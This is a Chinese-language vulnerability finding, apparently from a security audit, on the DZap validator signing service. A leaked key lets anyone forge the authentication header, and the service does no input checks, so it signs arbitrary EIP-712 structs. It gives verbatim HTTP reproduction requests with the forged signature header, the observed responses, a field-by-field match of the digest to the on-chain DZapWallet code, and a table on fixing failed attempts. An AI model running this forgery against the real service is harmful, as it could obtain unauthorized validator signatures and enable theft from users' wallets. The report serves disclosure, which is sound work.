# DZap validator 出签服务：EIP-191 signature 头可伪造 + 任意 struct 出签

> 与既有 DZap 条目的关系（不是重复）：
> - `dzap-swapfacetv2-fee-signature-scope-excludes-amount-recipie` / `dzap-zapcore-*` = **链上合约**签名域不覆盖金额；
> - `dzap-buildtx-estimategas-fail-echo-full-calldata-signature` = buildTx 失败回显泄露 calldata + 签名；
> - **本条** = **链下出签服务**的鉴权中间件可被泄露单钥伪造，且业务层对请求体零校验 → 任意 chainId / 钱包 / calldata 都能换到 validator 签名。

## 一、前置条件
1. 持有 `MESSAGE_SIGN_PRIVATE_KEY` 对应的私钥（该私钥在 core-backend `.env` 中泄露；其派生地址即 `API_SIGNATURE_PUBLIC_KEY` / `MESSAGE_VERIFY_PUBLIC_KEY` = `0x052cd9f3…1d9ef1`，pub sha256[:16]=`542e72408b9bdc4c`，priv sha256[:16]=`33ca36142a8fa2eb` —— 只留掩码，不要存原值）。
2. 无需任何账号、token 或链上资产。
3. 签名原文必须是 `JSON.stringify(req.body)`，**键序与提交体一致**（不一致 → 400）。
4. 零广播：本流程只出签，不上链、不写库。

## 二、鉴权实现（源码事实）
```
apps/validator/src/middleware/signature.ts:20-48
  req.headers.signature 缺失      → 401 {"status":"error","message":"Unauthorized"}   (43B)
  !isHex(signature)               → 400
  verifyMessage({address: envConfig.apiSignaturePublicKey,
                 message: JSON.stringify(req.body), signature}) → 失败 400
  通过后 req.body 原样流入业务层
```
- **无 chainId 校验、无字段白名单、无重放防护、无分支可跳过**。
- 路由仅 3 条（`router.ts:8/10/12`）：`/validator/sign`、`/validator/bridge/sign`、`/validator/refund/sign`；根 `GET /` 返回 `{"status":"OK"}` 且不经过鉴权（中间件只挂 `/validator` 前缀）。

## 三、复现（4 发，逐发原样）

### ① 负控：无 signature 头
```
POST /validator/refund/sign HTTP/1.1
Host: <validator-host>
Content-Type: application/json
User-Agent: Mozilla/5.0

{"chainId":8453,
 "walletAddress":"0x0000000000000000000000000000000000000000",
 "walletOwner":"0x0000000000000000000000000000000000000000",
 "txnId":"0x0000000000000000000000000000000000000000000000000000000000000000",
 "deadline":{"__type":"bigint","value":"1"},
 "nonce":{"__type":"bigint","value":"1"},
 "walletCallData":"0x"}
```
→ **401 / 43B** `{"status":"error","message":"Unauthorized"}`

### ② 同一 body + 伪造 signature 头 → 直接出签
```
signature: 0x<personal_sign(MESSAGE_SIGN_PRIVATE_KEY, JSON.stringify(上面的 body))>
```
→ **200 / 171B**
```json
{"status":"success","data":"0x<65B EIP-712 签名>"}
```
决定性：服务端对 `chainId=8453` / 全零钱包 / 全零 txnId / 空 calldata **零校验**直接出签；`sender` 由 `verifyAndSign.ts:85-96` 在 refund 路径**硬编码**为目标链 `dzapContracts[chainId].executorContract`（本例 `0xFA6856…b3Ae`）。

### ③ 第三条路由此前从未探测
```
POST /validator/sign  body {}
（无头）→ 401 / 43B
（带伪造头）→ 500 / 95B {"status":"error","message":"Cannot read properties of undefined (reading 'executorContract')"}
```
→ 证明鉴权通过后确实进入业务层，且 `chainId` 未做白名单（undefined 索引 `dzapContracts`），错误文本原样回显内部代码语义。

### ④ 出签 digest 与链上口径逐字段对齐（离线 0 发包）
按 `DZapWallet.sol:112-113`：
```
msgHash = keccak256(abi.encode(TYPEHASH, _txId, msg.sender, _deadline, _nonce, keccak256(_data)))
digest  = \x19\x01 ‖ _DOMAIN_SEPARATOR ‖ msgHash
DOMAIN_SEPARATOR = keccak256(abi.encode(TYPEHASH,'DZapWallet','1',block.chainid,address(this),_salt))
salt = keccak256(abi.encode(owner, 'DZapZapWallet'))
```
vs `apps/validator/src/services/signature.ts:27-75`：
```
types  : SignedValidatorData(bytes32 txId,address sender,uint256 deadline,uint256 nonce,bytes32 data)
domain : {name:'DZapWallet', version:'1', chainId, verifyingContract:walletAddress, salt:walletFactory.getWalletSalt(walletOwner)}
values : {txId, sender, deadline, nonce, data:keccak256(walletCallData)}
```
⇒ 字段顺序、domain 五元组、`data=keccak256(calldata)` **完全一致**；`walletOwner` 只进 salt、不进签名明文。
⇒ 铸造的签名在 EIP-712 口径上可被 `DZapExecutor.execute → DZapWallet.execute` 路径原样消费；`refund` 路径硬编码的 sender 正好等于执行侧 `msg.sender`（DZapExecutor 合约地址）。

## 四、判据
| 观测 | 含义 |
|---|---|
| 无头 401 / 43B `Unauthorized` | 鉴权中间件覆盖该路由（非 404、非公开） |
| 带伪造头 200 / 171B `{"status":"success","data":"0x…"}` | 鉴权被绕过 + 业务层零校验出签 |
| 带伪造头 500 `Cannot read properties of undefined` | 鉴权已过、进入业务层（`chainId` 未白名单） |
| 同 URL 仅差一个头 401 ↔ 200/500 | 严格「有头/无头」二分，排除 WAF/统一拦截层的伪 200 |

## 五、影响与剩余闸门
- 伪造头下可对**任意 chainId、任意 walletAddress/walletOwner（决定 domain 与 salt）、任意 walletCallData** 铸造 validator 签名；sender 位由服务端自动填成目标链 DZapExecutor。
- 仅剩两道**链上**闸门：`DZapWalletManager` 的 validator 白名单（validator-1/2 的 KMS 地址未在任何落盘文件中出现，**未坐实**）、`DZapExecutor` 的 executor 白名单（另一任务已在 Base/Avalanche 实测 false）。
- 出签密钥在 GCP KMS（`projects/dzapprod/locations/europe-north1/keyRings/DZap-Wallet/cryptoKeys/validator-${n}`），非明文私钥；validator-1/2 是两把独立 key（同 body 出两份不同 65B 签名）。
- 定级 **high**（任意 struct 出签 + 鉴权可绕），不升 critical（链上白名单未坐实 + 未实际消费签名）。

## 六、证伪条件
1. 若 200 系 WAF/统一拦截层伪造 → ①③④ 应同态；实测同 URL 仅差一个头即 401 ↔ 200/500，二分成立，排除伪 200。
2. 若服务端真做字段校验 → ② 的全零地址 + `chainId=8453` 应回 400/422，实测 200。

## 七、失败常见原因
| 现象 | 原因 |
|---|---|
| 400 而非 200 | `signature` 不是 hex，或签名原文不是 `JSON.stringify(req.body)`（键序/空格不一致） |
| 401 | 完全没带 `signature` 头，或私钥与 `apiSignaturePublicKey` 不配对 |
| 404 | 打错路由；只有 `/validator/{sign,bridge/sign,refund/sign}` 三条 |
| 500 `executorContract` | `chainId` 不在 `dzapContracts` 白名单 —— 这正是「无入参 schema 校验」的证据，不是失败 |
| 想直接看根路径判活 | `GET /` 返回 `{"status":"OK"}` 且**不经过鉴权**，可用来确认服务身份 |